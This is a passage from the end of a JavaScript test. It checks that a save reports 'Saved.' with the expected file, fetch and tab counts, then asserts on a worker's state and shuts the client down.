      if (!/^Saved\./.test(r.text) || files !== 1 || came !== 1 || tabs) wrong.push(`${ms}: ${r.text} files ${files}, fetched ${came}, tabs ${tabs}`);
    }
    assert.equal(await c.worker("return globalThis.forced"), 3, "the moment was met each time");
    assert.deepEqual(wrong, []);
  } finally {
    await c.stop();
  }
});
